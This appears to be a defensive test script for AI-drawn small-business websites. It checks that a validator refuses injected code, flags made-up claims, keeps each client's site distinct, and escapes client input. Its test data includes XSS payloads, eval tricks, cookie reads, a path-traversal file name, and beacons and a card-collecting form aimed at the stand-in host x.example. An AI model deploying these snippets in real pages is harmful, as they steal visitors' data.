// Sites that Claude draws from zero (2026-12-26), offline: what may not be in a drawing, that two clients never get the same one, and how a drawing becomes the client's real home page.
// The drawing here is the handmade driving school (scripts/fixtures/drawn-driving). What an artist's drawings look like is for people to judge; this proves the walls around them.
import fs from "node:fs";
import { parse } from "acorn";
import { packTools, toolsModule, TOOLS_FILE } from "./build-drawing-tools.mjs";
import { drivingFacts, drivingFiles, drivingPrint } from "./lib/drawn-sample.mjs";
import { drawnPlan, drawnSite } from "../supabase/functions/_shared/drawn-build.mjs";
import { drawingMark, drawnTooClose, judgeDrawing, pictureGap, sameIdea } from "../supabase/functions/_shared/drawing-judge.mjs";
import { checkDrawing, contrast, DRAWN_LIMITS } from "../supabase/functions/_shared/drawn-site.mjs";
import { factText, normalizeFacts } from "../supabase/functions/_shared/site-ideas.mjs";
import { applyStaticSeo, staticSeoFacts } from "../supabase/functions/_shared/static-seo.mjs";

let failures = 0;
const check = (name, ok, extra = "") => { if (!ok) failures += 1; console.log(`${ok ? "PASS" : "FAIL"}  ${name}${ok ? "" : ` ${typeof extra === "string" ? extra : JSON.stringify(extra).slice(0, 700)}`}`); };
const good = drivingFiles(); const services = drivingFacts.services;
const facts = normalizeFacts({ ...drivingFacts, answers: [] }); const known = { parse, services, facts: factText(facts), trade: facts.type, gist: "practice lot from above", prints: [drivingPrint(), drivingPrint(1)] };

// ---- the walls
check("the handmade drawing passes", checkDrawing(good, { parse, services }).problems.length === 0, checkDrawing(good, { parse, services }).problems);
const refused = (edit) => { const files = { ...good }; edit(files); return checkDrawing(files, { parse, services }).problems; };
const js = (code) => (f) => { f["site.js"] += `\n${code}\n`; }; const html = (code) => (f) => { f["page.html"] = f["page.html"].replace("</main>", `${code}</main>`); }; const css = (code) => (f) => { f["style.css"] += `\n${code}\n`; };
const attacks = {
  "asking the network": js('fetch("/x");'), "asking the network through another name": js("const f = globalThis; f.fetch;"), "the network by a built-up name": js('window["fe" + "tch"]("/x");'), "an old way to the network": js("new XMLHttpRequest();"), "a socket": js('new WebSocket("wss://x.example");'), "a beacon": js('navigator.sendBeacon("/x", "y");'),
  "code from text": js('eval("1");'), "code from text, hidden": js('(() => 1).constructor("return 1")();'), "a function from text": js('new Function("return 1")();'), "a timer with text": js('setTimeout("x()", 10);'), "loading code later": js('import("./draw.js");'), "code from elsewhere": js('import x from "https://x.example/a.js";'),
  "reading the browser's storage": js('localStorage.getItem("x");'), "reading cookies": js("document.cookie;"), "reading cookies, spelled apart": js('document["coo" + "kie"];'), "leaving the page": js('location.href = "https://x.example";'), "opening a window": js('window.open("https://x.example");'), "talking to the frame around it": js('parent.postMessage("x", "*");'),
  "writing page code": js('document.body.innerHTML = "<b>x</b>";'), "writing page code, another way": js('document.body.insertAdjacentHTML("beforeend", "x");'), "making a script": js('document.createElement("script");'), "making a frame": js('document.createElement("iframe");'), "a picture from elsewhere": js('new Image().src = "https://x.example/p.gif?d=1";'),
  "a script in the page": html("<script>1</script>"), "a handler in the page": html('<p onclick="x()">Hi</p>'), "a frame in the page": html('<iframe src="/x"></iframe>'), "a form of its own": html('<form action="https://x.example"><input name="card"></form>'), "a link to somewhere else": html('<a href="https://x.example">More</a>'), "a script link": html('<a href="javascript:alert(1)">More</a>'), "a picture address in the page": html('<img src="https://x.example/p.gif" alt="">'), "a hidden redirect": html('<meta http-equiv="refresh" content="0;url=https://x.example">'), "a broken tag that hides something": html("<p title='<script>1</script>' <b>"),
  "a style from elsewhere": css('@import url("https://x.example/a.css");'), "a picture in the style": css('body{background:url(https://x.example/p.png)}'), "an escaped address in the style": css("body{background:u\\72l(//x.example/p)}"),
  "a file that does not belong": (f) => { f["extra.html"] = "<p>x</p>"; }, "a way out of its folder": (f) => { f["../index.html"] = "<p>x</p>"; }, "a font that is something else": (f) => { f["overpass-latin-400-normal.woff2"] = Buffer.from("<svg onload=x>").toString("base64"); }, "too much code": (f) => { f["site.js"] += `// ${"x".repeat(DRAWN_LIMITS.js)}`; }, "no contact form": (f) => { f["page.html"] = f["page.html"].replace(' data-put="form"', ""); }, "a service that is missing": (f) => { f["page.html"] = f["page.html"].replace(' data-put="service" data-name="Test day"', ' data-put="service" data-name="One lesson"'); }, "letters nobody can read": (f) => { const look = JSON.parse(f["look.json"]); look.colors.ink = look.colors.paper; f["look.json"] = JSON.stringify(look); }, "code that does not run": js("const = 5;"),
};
for (const [name, edit] of Object.entries(attacks)) check(`turned away: ${name}`, refused(edit).length > 0);
check("odd input is an answer, never a crash", [null, {}, { "page.html": 5 }, { "page.html": "<", "style.css": "{", "site.js": "", "look.json": "[" }].every((f) => checkDrawing(f, { parse, services }).problems.length > 0));

// ---- the words
const judged = (edit, more = {}) => { const files = { ...good }; edit?.(files); return judgeDrawing(files, { ...known, ...more }); };
check("the handmade drawing may be shown", !judged().reasons && judged().mark.v === 2, judged().reasons);
const said = (text) => judged(html(`<p>${text}</p>`)).reasons ?? [];
for (const [name, text] of Object.entries({ "a made-up price": "Ten lessons are $550.", "a made-up year": "Teaching since 1998.", "a promise": "Licensed and insured, always.", "a filler phrase": "We elevate your driving journey.", "a placeholder": "Your photo here", "an emoji": "Drive safe 🚗" })) check(`sent back: ${name}`, said(text).length > 0);
check("a made-up price that only the script writes is found too", (judged(js('document.querySelector("h1").title = "Now only $19 for a lesson";')).reasons ?? []).length > 0);

// ---- no two alike
const mine = judged().mark; const recolored = { ...mine, prints: mine.prints, code: [], runs: [], colors: ["#101010", "#fefefe", "#ff00aa"], fonts: ["A", "B"] };
check("the same code, the same picture or the same headline as another client goes back", drawnTooClose(mine, [mine]) && drawnTooClose(mine, [recolored]) && drawnTooClose(mine, [{ ...recolored, prints: [], runs: mine.runs }]));
const other = { v: 2, gist: "x", prints: [drivingPrint(4), drivingPrint(5)], code: ["1", "2"], fonts: ["A", "B"], colors: ["#101010", "#fefefe", "#ff00aa"], runs: [] };
check("another site next door does not get in the way", drawnTooClose(mine, [other]) === "" && drawnTooClose(mine, [null, {}, { v: 1 }]) === "", drawnTooClose(mine, [other]));
check("a small change is still the same site", (() => { const files = { ...good }; files["site.js"] = files["site.js"].replace(/0\.5/g, "0.52"); return drawnTooClose({ ...drawingMark({ files, look: JSON.parse(good["look.json"]), texts: ["Other words here now"], headline: "Something else entirely" }, "", []) }, [mine]) !== ""; })());
check("light and dark turned around or other colors do not hide the same picture", pictureGap(drivingPrint(), drivingPrint()).far === 0 && pictureGap(drivingPrint(), drivingPrint(3)).shape < 0.9);
check("two ideas about the same scene are the same idea, whatever the order of the words", sameIdea("practice lot from above, low sun", "a low sun over the practice lot, seen from above") && !sameIdea("practice lot from above", "river mist over old boats"));
check("what is remembered holds no word of the client", !/Ines|Halvorsen|Duluth|Slow Lane|bus/i.test(JSON.stringify(mine)));

// ---- it becomes the client's home page
const site = drawnSite(good, { parse }); const talksTo = ["https://db.example.co/functions/v1/lead", "https://db.example.co/functions/v1/count", "http://plain.example"];
const config = { business: { name: "Slow Lane", phone: "(218) 555-0142", email: "ines@example.com", serviceArea: "Duluth, Minnesota" }, services: [{ title: "One lesson", page: "/one-lesson" }, { title: "Five lessons" }, { title: "Test day" }], brand: {}, gallery: { items: [] }, reviews: { items: [] } };
const home = site.home(config, { pageIds: ["home", "services", "contact"], parts: {}, talksTo });
check("the real phone number, address, menu and form place are in it", ["tel:", "(218) 555-0142", "mailto:ines@example.com", 'data-put="form"', "Services", "Contact"].every((t) => home.includes(t)), home.slice(0, 900));
check("only our own addresses can be reached from it, and no code from elsewhere runs", /connect-src 'self' https:\/\/db\.example\.co;/.test(home) && /script-src 'self' https:\/\/challenges\.cloudflare\.com;/.test(home) && !/unsafe-eval|script-src[^;]*unsafe-inline|plain\.example/.test(home));
check("the policy stands before anything that loads", home.indexOf("Content-Security-Policy") < home.indexOf("<link") && home.indexOf("Content-Security-Policy") < home.indexOf("<script"));
const nasty = site.home({ ...config, business: { ...config.business, name: '"><script>alert(1)</script>', serviceArea: "<img src=x onerror=alert(1)>", email: 'x"@y.z' }, gallery: { items: [{ src: "https://x.example/a.jpg", alt: "x" }, { src: 'gallery/a.jpg" onerror="x', alt: "x" }] } }, { pageIds: ["home"], parts: {}, talksTo });
check("what a client typed can never become code on the page", !/<script>alert|<img src=x|onerror="|x\.example/.test(nasty));
const bare = site.home({ business: { name: "Slow Lane" }, services: config.services }, { pageIds: ["home", "contact"], parts: {}, talksTo: [] });
check("without a phone, an address and photos those places are gone, not empty", !/tel:|mailto:|data-put="phone"|data-put="photos"/.test(bare), bare.match(/.{60}(tel:|mailto:|data-put="(phone|photos)").{40}/)?.[0]);
check("a service that has a page of its own links to it, the others to the list of services", /<a [^>]*href="\/one-lesson"[^>]*>One lesson<\/a>/.test(home) && /<a [^>]*href="\.\/services\.html"[^>]*>Five lessons<\/a>/.test(home), home.match(/.{120}(One|Five) lessons?<.{20}/gs));
const withParts = site.home(config, { pageIds: ["home", "contact"], parts: { app: true, shop: true, book: true }, talksTo }); check("a store and a booking page are in the menu when the client has them", withParts.includes('href="/shop"') && withParts.includes('href="/book"') && !home.includes('href="/shop"'));
const seo = applyStaticSeo(home, staticSeoFacts({ ...config, seo: { title: "Driving lessons in Duluth", description: "Lessons for adults who are scared of driving." } }));
check("the normal search step finds its places on this page", ["title", "description"].every((part) => seo.applied.includes(part)) && seo.html.includes("Driving lessons in Duluth"), [seo.applied, seo.skipped, seo.html?.slice(0, 900)]);
check("its files stay in a folder of their own", site.files.length >= 6 && site.files.every((f) => /^drawn\/[a-z0-9.-]+$/.test(f.path)) && site.files.some((f) => f.base64) && !site.files.some((f) => /page\.html|look\.json/.test(f.path)));
check("a rule of the drawing for every button does not reach into our chat window", site.files.find((f) => f.path === "drawn/look.css").text.endsWith("}\n[class^=nxq-ask],[class^=nxq-ask] :where(*){all:revert}[class^=nxq-ask][hidden]{display:none}\n") && site.files.find((f) => f.path === "drawn/style.css").text.startsWith("@layer base, drawing;\n@layer drawing {") && /"nxq-ask-launch"/.test(fs.readFileSync("templates/business-v2/assistant.js", "utf8")));
check("the other pages take its colors and letters", site.pagesStyle.includes("--button-start") && site.pagesStyle.includes("./drawn/overpass") && site.pagesStyle.includes("--display"));
check("the plan only remembers what the other pages need", JSON.stringify(drawnPlan({ idea: "The lot", look: site.look })).length < 1200);
check("a drawing that no longer passes stops the build instead of going online", (() => { try { drawnSite({ ...good, "site.js": 'fetch("/x")' }, { parse }); return false; } catch (e) { return /did not pass/.test(e.message); } })());
check("contrast is counted the way the standard does", Math.round(contrast("#000000", "#ffffff")) === 21 && contrast("#777777", "#ffffff") < 4.5);

// ---- the tools the artist gets are made from these same checks
check("the packed tools are up to date (if not: node scripts/build-drawing-tools.mjs)", fs.readFileSync(TOOLS_FILE, "utf8") === toolsModule(await packTools()));

console.log(failures ? `\n${failures} failed.` : "\nAll checks of drawn sites passed.");
process.exit(failures ? 1 : 0);
